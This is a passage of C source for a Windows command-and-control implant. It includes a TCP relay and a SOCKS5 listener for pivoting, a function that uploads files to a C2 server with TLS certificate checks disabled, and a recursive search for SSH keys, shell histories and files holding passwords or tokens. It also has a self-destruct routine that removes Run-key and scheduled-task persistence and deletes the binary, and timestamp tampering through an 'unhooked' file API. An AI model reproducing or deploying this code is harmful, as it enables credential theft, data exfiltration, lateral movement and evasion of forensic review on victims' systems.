        proxyInitialized = TRUE;
    }
}

// Function to relay data between sockets
void WINAPI relay_thread(void* param) {
    SOCKET* sockets = (SOCKET*)param;
    SOCKET from = sockets[0];
    SOCKET to = sockets[1];
    
    char buffer[4096];
    int bytesRead;
    
    while ((bytesRead = recv(from, buffer, sizeof(buffer), 0)) > 0) {
        if (send(to, buffer, bytesRead, 0) <= 0) {
            break;
        }
    }
    
    shutdown(from, SD_BOTH);
    shutdown(to, SD_BOTH);
    free(sockets);
    _endthread();
}

// Your proxy_thread function using your exact structures
void WINAPI proxy_thread(void* param) {
    ProxyThreadData* data = (ProxyThreadData*)param;
    
    // Conectar al servidor destino
    SOCKET server = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (server == INVALID_SOCKET) {
        goto cleanup;
    }
    
    struct sockaddr_in serverAddr = {0};
    serverAddr.sin_family = AF_INET;
    serverAddr.sin_addr.s_addr = inet_addr(data->targetIP);
    serverAddr.sin_port = htons(data->targetPort);
    
    if (connect(server, (struct sockaddr*)&serverAddr, sizeof(serverAddr)) != 0) {
        printf("[-] Failed to connect to target %s:%d\n", data->targetIP, data->targetPort);
        closesocket(server);
        goto cleanup;
    }
    
    // Actualizar tu ProxySession original
    if (data->session) {
        EnterCriticalSection(&proxyMutex);
        data->session->server = server;
        LeaveCriticalSection(&proxyMutex);
    }
    
    printf("[+] Connected: client -> %s:%d -> %s:%d\n", 
           data->listenIP, data->listenPort, 
           data->targetIP, data->targetPort);
    
    // Create threads for bidirectional relaying
    SOCKET* relay1 = (SOCKET*)malloc(2 * sizeof(SOCKET));
    SOCKET* relay2 = (SOCKET*)malloc(2 * sizeof(SOCKET));
    
    if (relay1 && relay2) {
        relay1[0] = data->client;
        relay1[1] = server;
        relay2[0] = server;
        relay2[1] = data->client;
        
        HANDLE thread1 = (HANDLE)_beginthread(relay_thread, 0, relay1);
        HANDLE thread2 = (HANDLE)_beginthread(relay_thread, 0, relay2);
        
        HANDLE threads[2] = {thread1, thread2};
        WaitForMultipleObjects(2, threads, FALSE, INFINITE);
    }
    
cleanup:
    // Limpiar usando tu estructura ProxySession
    if (data->session) {
        EnterCriticalSection(&proxyMutex);
        data->session->active = FALSE;
        if (data->session->client != INVALID_SOCKET) {
            closesocket(data->session->client);
            data->session->client = INVALID_SOCKET;
        }
        if (data->session->server != INVALID_SOCKET) {
            closesocket(data->session->server);
            data->session->server = INVALID_SOCKET;
        }
        LeaveCriticalSection(&proxyMutex);
    }
    
    if (relay1) free(relay1);
    if (relay2) free(relay2);
    free(data);
    _endthread();
}

// Thread para aceptar conexiones
void WINAPI proxy_accept_thread(void* param) {
    ProxyListener* listener = (ProxyListener*)param;
    
    while (listener->running) {
        struct sockaddr_in clientAddr;
        int clientAddrLen = sizeof(clientAddr);
        
        SOCKET client = accept(listener->listenSocket, (struct sockaddr*)&clientAddr, &clientAddrLen);
        if (client == INVALID_SOCKET) {
            if (listener->running) {
                Sleep(100);
            }
            continue;
        }
        
        // Buscar slot libre en proxySessions (tu array original)
        EnterCriticalSection(&proxyMutex);
        
        ProxySession* session = NULL;
        for (int i = 0; i < 100; i++) {
            if (!proxySessions[i].active) {
                session = &proxySessions[i];
                break;
            }
        }
        
        if (session) {
            // Usar tu estructura ProxySession exacta
            session->client = client;
            session->server = INVALID_SOCKET;
            session->active = TRUE;
            strncpy(session->listenIP, listener->listenIP, sizeof(session->listenIP) - 1);
            session->listenIP[sizeof(session->listenIP) - 1] = '\0';
            session->listenPort = listener->listenPort;
            
            // Crear tu ProxyThreadData exacta
            ProxyThreadData* data = (ProxyThreadData*)malloc(sizeof(ProxyThreadData));
            if (data) {
                data->client = client;
                strncpy(data->listenIP, listener->listenIP, sizeof(data->listenIP) - 1);
                data->listenIP[sizeof(data->listenIP) - 1] = '\0';
                data->listenPort = listener->listenPort;
                strncpy(data->targetIP, listener->targetIP, sizeof(data->targetIP) - 1);
                data->targetIP[sizeof(data->targetIP) - 1] = '\0';
                data->targetPort = listener->targetPort;
                data->session = session;
                
                // Use your original proxy_thread function
                _beginthread(proxy_thread, 0, (void*)data);
                
                if (numProxySessions < 100) {
                    numProxySessions++;
                }
            } else {
                session->active = FALSE;
                closesocket(client);
            }
        } else {
            printf("[-] No available session slots\n");
            closesocket(client);
        }
        
        LeaveCriticalSection(&proxyMutex);
    }
    
    _endthread();
}

BOOL startProxy(const char* listenAddr, const char* targetAddr) {
    initProxy();
    
    char listenIP[16] = {0}, targetIP[16] = {0};
    int listenPort = 0, targetPort = 0;
    
    if (sscanf(listenAddr, "%15[^:]:%d", listenIP, &listenPort) != 2 ||
        sscanf(targetAddr, "%15[^:]:%d", targetIP, &targetPort) != 2) {
        return FALSE;
    }
    
    if (listenPort <= 0 || listenPort > 65535 || 
        targetPort <= 0 || targetPort > 65535) {
        return FALSE;
    }
    
    printf("[*] Starting proxy: %s -> %s\n", listenAddr, targetAddr);
    
    // Verificar si ya existe
    EnterCriticalSection(&proxyMutex);
    for (int i = 0; i < numProxyListeners; i++) {
        if (strcmp(proxyListeners[i].listenIP, listenIP) == 0 && 
            proxyListeners[i].listenPort == listenPort &&
            proxyListeners[i].running) {
            LeaveCriticalSection(&proxyMutex);
            return FALSE;
        }
    }
    
    // Buscar slot libre para listener
    ProxyListener* listener = NULL;
    for (int i = 0; i < 10; i++) {
        if (!proxyListeners[i].running) {
            listener = &proxyListeners[i];
            break;
        }
    }
    
    if (!listener) {
        LeaveCriticalSection(&proxyMutex);
        return FALSE;
    }
    LeaveCriticalSection(&proxyMutex);
    
    // Crear socket de escucha
    SOCKET listenSock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listenSock == INVALID_SOCKET) {
        return FALSE;
    }
    
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = inet_addr(listenIP);
    addr.sin_port = htons(listenPort);
    
    int opt = 1;
    setsockopt(listenSock, SOL_SOCKET, SO_REUSEADDR, (char*)&opt, sizeof(opt));
    
    if (bind(listenSock, (struct sockaddr*)&addr, sizeof(addr)) != 0 ||
        listen(listenSock, 5) != 0) {
        closesocket(listenSock);
        return FALSE;
    }
    
    // Configurar listener
    EnterCriticalSection(&proxyMutex);
    strncpy(listener->listenIP, listenIP, sizeof(listener->listenIP) - 1);
    listener->listenIP[sizeof(listener->listenIP) - 1] = '\0';
    strncpy(listener->targetIP, targetIP, sizeof(listener->targetIP) - 1);
    listener->targetIP[sizeof(listener->targetIP) - 1] = '\0';
    listener->listenPort = listenPort;
    listener->targetPort = targetPort;
    listener->listenSocket = listenSock;
    listener->running = TRUE;
    
    // CLAVE: Thread separado - NO bloquea
    _beginthread(proxy_accept_thread, 0, listener);
    
    if (numProxyListeners < 10) {
        numProxyListeners++;
    }
    LeaveCriticalSection(&proxyMutex);
    
    printf("[+] Proxy listening on %s:%d -> %s:%d\n", listenIP, listenPort, targetIP, targetPort);
    return TRUE;
}

BOOL stopProxy(const char* listenAddr) {
    initProxy();
    
    char ip[16] = {0};
    int port = 0;
    
    if (sscanf(listenAddr, "%15[^:]:%d", ip, &port) != 2) {
        return FALSE;
    }
    
    EnterCriticalSection(&proxyMutex);
    
    // Buscar y detener listener
    BOOL found = FALSE;
    for (int i = 0; i < numProxyListeners; i++) {
        if (proxyListeners[i].running &&
            strcmp(proxyListeners[i].listenIP, ip) == 0 && 
            proxyListeners[i].listenPort == port) {
            
            proxyListeners[i].running = FALSE;
            if (proxyListeners[i].listenSocket != INVALID_SOCKET) {
                closesocket(proxyListeners[i].listenSocket);
                proxyListeners[i].listenSocket = INVALID_SOCKET;
            }
            found = TRUE;
            break;
        }
    }
    
    // Cerrar sesiones usando tu estructura ProxySession original
    for (int i = 0; i < numProxySessions; i++) {
        if (proxySessions[i].active &&
            strcmp(proxySessions[i].listenIP, ip) == 0 && 
            proxySessions[i].listenPort == port) {
            
            proxySessions[i].active = FALSE;
            if (proxySessions[i].client != INVALID_SOCKET) {
                closesocket(proxySessions[i].client);
                proxySessions[i].client = INVALID_SOCKET;
            }
            if (proxySessions[i].server != INVALID_SOCKET) {
                closesocket(proxySessions[i].server);
                proxySessions[i].server = INVALID_SOCKET;
            }
        }
    }
    
    LeaveCriticalSection(&proxyMutex);
    cleanupProxy();
    return found;
}

void cleanupProxy() {
    if (!proxyInitialized) return;
    
    EnterCriticalSection(&proxyMutex);
    
    for (int i = 0; i < numProxyListeners; i++) {
        if (proxyListeners[i].running) {
            proxyListeners[i].running = FALSE;
            if (proxyListeners[i].listenSocket != INVALID_SOCKET) {
                closesocket(proxyListeners[i].listenSocket);
            }
        }
    }
    
    for (int i = 0; i < numProxySessions; i++) {
        if (proxySessions[i].active) {
            proxySessions[i].active = FALSE;
            if (proxySessions[i].client != INVALID_SOCKET) {
                closesocket(proxySessions[i].client);
            }
            if (proxySessions[i].server != INVALID_SOCKET) {
                closesocket(proxySessions[i].server);
            }
        }
    }
    
    LeaveCriticalSection(&proxyMutex);
    DeleteCriticalSection(&proxyMutex);
    proxyInitialized = FALSE;
}

// Minimal SOCKS5 (CONNECT) listener for operator-side pivoting.
static BOOL socks_read_full(SOCKET sock, unsigned char* buffer, int length) {
    int received = 0;
    while (received < length) {
        int chunk = recv(sock, (char*)buffer + received, length - received, 0);
        if (chunk <= 0) {
            return FALSE;
        }
        received += chunk;
    }
    return TRUE;
}

static BOOL socks_write_full(SOCKET sock, const unsigned char* buffer, int length) {
    int sent = 0;
    while (sent < length) {
        int chunk = send(sock, (const char*)buffer + sent, length - sent, 0);
        if (chunk <= 0) {
            return FALSE;
        }
        sent += chunk;
    }
    return TRUE;
}

static void socks_relay_pair(SOCKET client, SOCKET server) {
    SOCKET* relay1 = (SOCKET*)malloc(2 * sizeof(SOCKET));
    SOCKET* relay2 = (SOCKET*)malloc(2 * sizeof(SOCKET));
    if (!relay1 || !relay2) {
        free(relay1);
        free(relay2);
        return;
    }
    relay1[0] = client;
    relay1[1] = server;
    relay2[0] = server;
    relay2[1] = client;
    HANDLE thread1 = (HANDLE)_beginthread(relay_thread, 0, relay1);
    HANDLE thread2 = (HANDLE)_beginthread(relay_thread, 0, relay2);
    HANDLE threads[2] = { thread1, thread2 };
    WaitForMultipleObjects(2, threads, FALSE, INFINITE);
}

void WINAPI socks_client_thread(void* param) {
    SocksConn* conn = (SocksConn*)param;
    SOCKET client = conn ? conn->client : INVALID_SOCKET;
    if (conn) {
        free(conn);
    }
    if (client == INVALID_SOCKET) {
        _endthread();
        return;
    }

    unsigned char greeting[2];
    if (!socks_read_full(client, greeting, 2) || greeting[0] != 0x05) {
        closesocket(client);
        _endthread();
        return;
    }
    int nmethods = greeting[1];
    unsigned char methods[255];
    if (nmethods > 0 && !socks_read_full(client, methods, nmethods)) {
        closesocket(client);
        _endthread();
        return;
    }
    unsigned char method_reply[2] = { 0x05, 0x00 };
    if (!socks_write_full(client, method_reply, 2)) {
        closesocket(client);
        _endthread();
        return;
    }

    unsigned char header[4];
    if (!socks_read_full(client, header, 4) || header[0] != 0x05) {
        closesocket(client);
        _endthread();
        return;
    }
    if (header[1] != 0x01) {
        unsigned char reject[10] = { 0x05, 0x07, 0x00, 0x01, 0, 0, 0, 0, 0, 0 };
        socks_write_full(client, reject, 10);
        closesocket(client);
        _endthread();
        return;
    }

    char target[256] = {0};
    unsigned short target_port = 0;
    if (header[3] == 0x01) {
        unsigned char addr[4];
        unsigned char port_bytes[2];
        if (!socks_read_full(client, addr, 4) || !socks_read_full(client, port_bytes, 2)) {
            closesocket(client);
            _endthread();
            return;
        }
        snprintf(target, sizeof(target), "%u.%u.%u.%u", addr[0], addr[1], addr[2], addr[3]);
        target_port = (unsigned short)((port_bytes[0] << 8) | port_bytes[1]);
    } else if (header[3] == 0x03) {
        unsigned char name_len = 0;
        if (!socks_read_full(client, &name_len, 1) || name_len == 0) {
            closesocket(client);
            _endthread();
            return;
        }
        unsigned char name[255];
        unsigned char port_bytes[2];
        if (!socks_read_full(client, name, name_len) || !socks_read_full(client, port_bytes, 2)) {
            closesocket(client);
            _endthread();
            return;
        }
        if (name_len >= sizeof(target)) {
            name_len = sizeof(target) - 1;
        }
        memcpy(target, name, name_len);
        target[name_len] = '\0';
        target_port = (unsigned short)((port_bytes[0] << 8) | port_bytes[1]);
    } else {
        unsigned char reject[10] = { 0x05, 0x08, 0x00, 0x01, 0, 0, 0, 0, 0, 0 };
        socks_write_full(client, reject, 10);
        closesocket(client);
        _endthread();
        return;
    }

    struct hostent* host = gethostbyname(target);
    if (!host || host->h_addrtype != AF_INET || !host->h_addr_list[0]) {
        unsigned char fail[10] = { 0x05, 0x04, 0x00, 0x01, 0, 0, 0, 0, 0, 0 };
        socks_write_full(client, fail, 10);
        closesocket(client);
        _endthread();
        return;
    }

    SOCKET server = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (server == INVALID_SOCKET) {
        unsigned char fail[10] = { 0x05, 0x01, 0x00, 0x01, 0, 0, 0, 0, 0, 0 };
        socks_write_full(client, fail, 10);
        closesocket(client);
        _endthread();
        return;
    }
    struct sockaddr_in server_addr = {0};
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(target_port);
    memcpy(&server_addr.sin_addr, host->h_addr_list[0], 4);
    if (connect(server, (struct sockaddr*)&server_addr, sizeof(server_addr)) != 0) {
        unsigned char fail[10] = { 0x05, 0x05, 0x00, 0x01, 0, 0, 0, 0, 0, 0 };
        socks_write_full(client, fail, 10);
        closesocket(server);
        closesocket(client);
        _endthread();
        return;
    }

    unsigned char ok[10] = { 0x05, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0 };
    if (!socks_write_full(client, ok, 10)) {
        closesocket(server);
        closesocket(client);
        _endthread();
        return;
    }
    printf("[+] SOCKS connect: %s:%u\n", target, (unsigned)target_port);
    fflush(stdout);
    socks_relay_pair(client, server);
    closesocket(client);
    closesocket(server);
    _endthread();
}

void WINAPI socks_accept_thread(void* param) {
    SocksListener* listener = (SocksListener*)param;
    while (listener->running) {
        struct sockaddr_in clientAddr;
        int clientAddrLen = sizeof(clientAddr);
        SOCKET client = accept(listener->listenSocket, (struct sockaddr*)&clientAddr, &clientAddrLen);
        if (client == INVALID_SOCKET) {
            if (listener->running) {
                Sleep(100);
            }
            continue;
        }
        SocksConn* conn = (SocksConn*)malloc(sizeof(SocksConn));
        if (!conn) {
            closesocket(client);
            continue;
        }
        conn->client = client;
        _beginthread(socks_client_thread, 0, (void*)conn);
    }
    _endthread();
}

BOOL startSocks(int listenPort) {
    if (listenPort <= 0 || listenPort > 65535) {
        return FALSE;
    }
    initProxy();
    EnterCriticalSection(&proxyMutex);
    for (int i = 0; i < numSocksListeners; i++) {
        if (socksListeners[i].running && socksListeners[i].listenPort == listenPort) {
            LeaveCriticalSection(&proxyMutex);
            return TRUE;
        }
    }
    SocksListener* listener = NULL;
    for (int i = 0; i < 10; i++) {
        if (!socksListeners[i].running) {
            listener = &socksListeners[i];
            break;
        }
    }
    LeaveCriticalSection(&proxyMutex);
    if (!listener) {
        return FALSE;
    }

    SOCKET listenSock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listenSock == INVALID_SOCKET) {
        return FALSE;
    }
    int opt = 1;
    setsockopt(listenSock, SOL_SOCKET, SO_REUSEADDR, (char*)&opt, sizeof(opt));
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons((unsigned short)listenPort);
    if (bind(listenSock, (struct sockaddr*)&addr, sizeof(addr)) != 0 ||
        listen(listenSock, 8) != 0) {
        closesocket(listenSock);
        return FALSE;
    }
    EnterCriticalSection(&proxyMutex);
    listener->listenSocket = listenSock;
    listener->listenPort = listenPort;
    listener->running = TRUE;
    if (numSocksListeners < 10) {
        numSocksListeners++;
    }
    _beginthread(socks_accept_thread, 0, listener);
    LeaveCriticalSection(&proxyMutex);
    printf("[+] SOCKS5 listening on 0.0.0.0:%d\n", listenPort);
    fflush(stdout);
    return TRUE;
}

BOOL stopSocks(int listenPort) {
    initProxy();
    EnterCriticalSection(&proxyMutex);
    BOOL found = FALSE;
    for (int i = 0; i < numSocksListeners; i++) {
        if (socksListeners[i].running && socksListeners[i].listenPort == listenPort) {
            socksListeners[i].running = FALSE;
            if (socksListeners[i].listenSocket != INVALID_SOCKET) {
                closesocket(socksListeners[i].listenSocket);
                socksListeners[i].listenSocket = INVALID_SOCKET;
            }
            found = TRUE;
            break;
        }
    }
    LeaveCriticalSection(&proxyMutex);
    return found;
}

// Simplified function for directory compression
BOOL compressDirectory(const char* dirPath) {
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), 
        "powershell -command \\"Compress-Archive -Path '%s\\\\*' -DestinationPath '%s.zip' -Force\\"", 
        dirPath, dirPath);
    
    return system(cmd) == 0;
}

// Para netconfig
char* getNetworkConfig() {
    return exec_cmd("ipconfig /all");
}

BOOL UploadFileToC2(const char* url, const char* filePath) {
    FILE* fp = fopen(filePath, "rb");
    if (!fp) {
        printf("[-] Cannot open file: %s\n", filePath);
        fflush(stdout);
        return FALSE;
    }

    fseek(fp, 0, SEEK_END);
    DWORD fileSize = ftell(fp);
    fseek(fp, 0, SEEK_SET);

    BYTE* fileData = malloc(fileSize);
    if (!fileData) {
        fclose(fp);
        return FALSE;
    }
    fread(fileData, 1, fileSize, fp);
    fclose(fp);

    const char* boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW";
    const char* filename = strrchr(filePath, '\\\\');
    filename = filename ? filename + 1 : filePath;

    // Calculate multipart body size
    DWORD bodySize = 0;
    bodySize += strlen("--") + strlen(boundary) + strlen("\r\n");
    bodySize += strlen("Content-Disposition: form-data; name=\\"file\\"; filename=\\"") + strlen(filename) + strlen("\\"\r\n");
    bodySize += strlen("Content-Type: application/octet-stream\r\n\r\n");
    bodySize += fileSize;
    bodySize += strlen("\r\n--") + strlen(boundary) + strlen("--\r\n");

    char* body = malloc(bodySize);
    if (!body) {
        free(fileData);
        return FALSE;
    }

    char* ptr = body;
    ptr += sprintf(ptr, "--%s\r\n", boundary);
    ptr += sprintf(ptr, "Content-Disposition: form-data; name=\\"file\\"; filename=\\"%s\\"\r\n", filename);
    ptr += sprintf(ptr, "Content-Type: application/octet-stream\r\n\r\n");
    memcpy(ptr, fileData, fileSize);
    ptr += fileSize;
    ptr += sprintf(ptr, "\r\n--%s--\r\n", boundary);

    free(fileData);

    HINTERNET hSession = NULL;
    HINTERNET hConnect = NULL;
    HINTERNET hRequest = NULL;
    BOOL result = FALSE;

    do {
        hSession = WinHttpOpen(
            USER_AGENT,
            WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
            WINHTTP_NO_PROXY_NAME,
            WINHTTP_NO_PROXY_BYPASS,
            0
        );
        if (!hSession) break;

        // Parse URL
        char host[256], path[512];
        int port = 443;
        const char* host_start = url;
        BOOL secure = FALSE;

        if (strncmp(url, "https://", 8) == 0) {
            host_start = url + 8;
            port = 443;
            secure = TRUE;
        } else if (strncmp(url, "http://", 7) == 0) {
            host_start = url + 7;
            port = 80;
            secure = FALSE;
        } else {
            break;
        }

        const char* path_start = strchr(host_start, '/');
        const char* port_start = strchr(host_start, ':');

        if (port_start && (!path_start || port_start < path_start)) {
            int host_len = port_start - host_start;
            strncpy(host, host_start, host_len);
            host[host_len] = '\0';
            port = atoi(port_start + 1);
            if (path_start) {
                strcpy(path, path_start);
            } else {
                strcpy(path, "/");
            }
        } else if (path_start) {
            int host_len = path_start - host_start;
            strncpy(host, host_start, host_len);
            host[host_len] = '\0';
            strcpy(path, path_start);
        } else {
            strcpy(host, host_start);
            strcpy(path, "/");
        }

        hConnect = WinHttpConnect(hSession, UTF8ToWide(host), port, 0);
        if (!hConnect) break;

        DWORD request_flags = secure ? WINHTTP_FLAG_SECURE : 0;
        hRequest = WinHttpOpenRequest(
            hConnect,
            L"POST",
            UTF8ToWide(path),
            NULL,
            WINHTTP_NO_REFERER,
            WINHTTP_DEFAULT_ACCEPT_TYPES,
            request_flags
        );
        if (!hRequest) break;

        if (secure) {
            DWORD flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                          SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                          SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
            WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
        }

        // === Add multipart Content-Type ===
        char contentType[256];
        snprintf(contentType, sizeof(contentType), "Content-Type: multipart/form-data; boundary=%s", boundary);
        WCHAR wContentType[512];
        MultiByteToWideChar(CP_UTF8, 0, contentType, -1, wContentType, 512);
        if (!WinHttpAddRequestHeaders(hRequest, wContentType, -1, WINHTTP_ADDREQ_FLAG_ADD)) {
            printf("[-] Failed to add Content-Type header\n");
            break;
        }

        // === Enviar cuerpo multipart ===
        if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, body, bodySize, bodySize, 0)) {
            printf("[-] WinHttpSendRequest failed\n");
            break;
        }

        if (!WinHttpReceiveResponse(hRequest, NULL)) {
            printf("[-] WinHttpReceiveResponse failed\n");
            break;
        }

        DWORD statusCode = 0;
        DWORD statusCodeSize = sizeof(statusCode);
        if (WinHttpQueryHeaders(hRequest,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            NULL, &statusCode, &statusCodeSize, NULL)) {
            if (statusCode == 200) {
                printf("[+] Upload successful (HTTP 200)\n");
                result = TRUE;
            } else {
                printf("[-] Upload failed (HTTP %lu)\n", statusCode);
            }
        }

    } while (0);

    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    if (body) free(body);

    return result;
}

// === handleUpload: sends from the beacon to the C2 ===
BOOL handleUpload(const char* command) {
    const char* filePath = command + 7;  // "upload:"
    if (!filePath || !strlen(filePath)) return FALSE;

    if (!FileExistsA(filePath)) {
        printf("[-] File not found: %s", filePath);
        return FALSE;
    }

    char uploadUrl[512];
    snprintf(uploadUrl, sizeof(uploadUrl), "%s%s/upload", C2_URL, MALEABLE);

    if (UploadFileToC2(uploadUrl, filePath)) {
        printf("[+] Uploaded: %s", filePath);
        return TRUE;
    }
    printf("[-] Failed to upload: %s", filePath);
    return FALSE;
}

// Function to check whether a file exists
BOOL FileExistsA(const char* filePath) {
    return GetFileAttributesA(filePath) != INVALID_FILE_ATTRIBUTES;
}

// selfdestruct.c
void selfDestruct() {
    printf("[*] Initiating self-destruct...\\n");
    fflush(stdout);
    
    char exePath[MAX_PATH];
    if (!GetModuleFileNameA(NULL, exePath, MAX_PATH)) {
        printf("[-] Failed to get executable path\\n");
        return;
    }
    
    // Eliminar del registro
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, 
        "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run", 
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueA(hKey, "SystemMaintenance");
        RegCloseKey(hKey);
    }
    
    // Eliminar tarea programada
    system("schtasks /delete /tn \\"SystemMaintenanceTask\\" /f > nul 2>&1");
    
    // Preparar comando PowerShell robusto, ESCAPADO PARA BASH
    char cmd[2048];
    snprintf(cmd, sizeof(cmd),
        "cmd.exe /c "
        "timeout /t 3 > nul & "
        "powershell -Command \""
            "\$ErrorActionPreference='SilentlyContinue'; "
            "for(\$i=0; \$i -lt 5; \$i++){ "
                "Start-Sleep -Seconds 2; "
                "try{ Remove-Item -Force -Path '%s' -ErrorAction Stop; exit } catch{} "
            "}; "
            "Remove-ItemProperty -Path 'HKCU:\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run' -Name 'SystemMaintenance' -ErrorAction SilentlyContinue"
        "\" > nul 2>&1",
        exePath);
    
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, 
                      CREATE_NO_WINDOW | DETACHED_PROCESS,
                      NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } else {
        printf("[-] Failed to spawn cleanup process\n");
    }
    
    printf("[+] Self-destruct sequence activated. Exiting now...\n");
    fflush(stdout);
    
    ExitProcess(0);
}

char* stristr(const char* str, const char* pattern) {
    if (!str || !pattern) return NULL;

    size_t len_str = strlen(str);
    size_t len_pat = strlen(pattern);

    if (len_pat == 0) return (char*)str;
    if (len_pat > len_str) return NULL;

    for (size_t i = 0; i <= len_str - len_pat; i++) {
        if (_strnicmp(str + i, pattern, len_pat) == 0) {
            return (char*)(str + i);
        }
    }
    return NULL;
}
int isSensitiveFile(const char* filename) {
    // List of extensions or filenames considered "sensitive"
    const char* sensitiveExtensions[] = {
        ".env",
        ".txt",
        ".json",
        ".xml",
        ".ini",
        ".config",
        ".yaml",
        ".yml",
        ".bak",
        ".backup"
    };
    const int numExt = sizeof(sensitiveExtensions) / sizeof(sensitiveExtensions[0]);

    const char* dot = strrchr(filename, '.');
    if (!dot) return 0;  // No extension

    for (int i = 0; i < numExt; i++) {
        if (_stricmp(dot, sensitiveExtensions[i]) == 0) {
            return 1;
        }
    }

    const char* patterns[] = {
        "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519",
        ".bash_history", ".viminfo", "command_history",
        "ConsoleHost_history.txt", NULL
    };

    for (int i = 0; patterns[i] != NULL; i++) {
        if (strstr(filename, patterns[i]) != NULL) {
            return TRUE;
        }
    }

    // Also match specific filenames
    if (_stricmp(filename, "passwords.txt") == 0 ||
        _stricmp(filename, "secrets.txt") == 0 ||
        _stricmp(filename, "credentials.json") == 0) {
        return 1;
    }

    return 0;
}

char* searchCredentials(const char* basePath) {
    printf("[*] Searching for credentials in: %s\n", basePath);
    fflush(stdout);

    // Validar entrada
    if (!basePath || strlen(basePath) == 0) {
        return NULL;
    }

    char searchPath[MAX_PATH];
    if (strlen(basePath) + 3 >= MAX_PATH) {
        printf("[-] Path too long: %s\n", basePath);
        return NULL;
    }
    snprintf(searchPath, sizeof(searchPath), "%s\\\\*", basePath);

    WIN32_FIND_DATAA ffd;
    HANDLE hFind = FindFirstFileA(searchPath, &ffd);
    if (hFind == INVALID_HANDLE_VALUE) {
        return NULL;
    }

    // Patrones
    const char* patterns[] = {"password", "passwd", "pwd", "secret", "token", "api_key"};
    const int numPatterns = 6;

    // We use a large buffer, but with size control
    char* results = (char*)malloc(8192);
    if (!results) {
        FindClose(hFind);
        return NULL;
    }
    results[0] = '\0';
    size_t totalLen = 0; // Para evitar strlen en cada strcat

    do {
        // Saltar . y ..
        if (strcmp(ffd.cFileName, ".") == 0 || strcmp(ffd.cFileName, "..") == 0) {
            continue;
        }

        char filePath[MAX_PATH];
        if (strlen(basePath) + strlen(ffd.cFileName) + 2 >= MAX_PATH) {
            continue; // Path demasiado largo
        }
        snprintf(filePath, sizeof(filePath), "%s\\\\%s", basePath, ffd.cFileName);

        if (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            // Controlled recursion (avoid infinite depth)
            char* subResults = searchCredentials(filePath);
            if (subResults) {
                size_t subLen = strlen(subResults);
                if (totalLen + subLen + 2 < 8192 - 1) {
                    if (totalLen > 0) {
                        results[totalLen] = '\n';
                        totalLen++;
                    }
                    memcpy(results + totalLen, subResults, subLen);
                    totalLen += subLen;
                    results[totalLen] = '\0';
                } else {
                    printf("[-] Results buffer full, truncating...\n");
                    free(subResults);
                }
                free(subResults);
            }
        } else {
            // Verificar si es archivo sensible
            if (!isSensitiveFile(ffd.cFileName)) {
                continue;
            }

            FILE* file = fopen(filePath, "r");
            if (!file) continue;

            char line[1024];
            while (fgets(line, sizeof(line), file)) {
                // Ensure line is a valid string
                char* newline = strchr(line, '\n');
                if (newline) *newline = '\0';

                int matched = 0;
                for (int i = 0; i < numPatterns; i++) {
                    if (stristr(line, patterns[i])) {
                        char result[1024];
                        snprintf(result, sizeof(result), "[%s] %s: %s", ffd.cFileName, patterns[i], line);

                        size_t resultLen = strlen(result);
                        if (totalLen + resultLen + (totalLen > 0 ? 1 : 0) < 8192 - 1) {
                            if (totalLen > 0) {
                                results[totalLen] = '\n';
                                totalLen++;
                            }
                            memcpy(results + totalLen, result, resultLen);
                            totalLen += resultLen;
                            results[totalLen] = '\0';
                        } else {
                            printf("[-] Results buffer full, truncating...\n");
                            matched = 1;
                            break;
                        }
                        matched = 1;
                        break;
                    }
                }
                if (matched && totalLen >= 8192 - 100) {
                    // Casi lleno, no sigas
                    break;
                }
            }
            fclose(file);
        }
    } while (FindNextFileA(hFind, &ffd) != 0);

    FindClose(hFind);

    // Retornar solo si hay resultados
    if (totalLen == 0) {
        free(results);
        return NULL;
    }

    return results;
}




// Ofusca los timestamps de un archivo
BOOL obfuscateFileTimestamp(const char* filepath) {
    printf("[*] ofuscateFileTimestamp...\n");
    fflush(stdout);
    HANDLE hFile = CreateFileA_Unhooked(filepath,
        FILE_WRITE_ATTRIBUTES,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL);

    if (hFile == INVALID_HANDLE_VALUE) {
        return FALSE;
    }

    // Obtener la hora actual
    FILETIME ftNow;
    GetSystemTimeAsFileTime(&ftNow);

    // Modificar mtime y atime
    if (!SetFileTime(hFile, NULL, &ftNow, &ftNow)) {
        CloseHandle(hFile);
        return FALSE;
    }

    CloseHandle(hFile);
    return TRUE;
}

// Recorre directorios buscando archivos sensibles
void obfuscateFileTimestamps(const char* basePath, int depth) {
    // Avoid very deep recursion
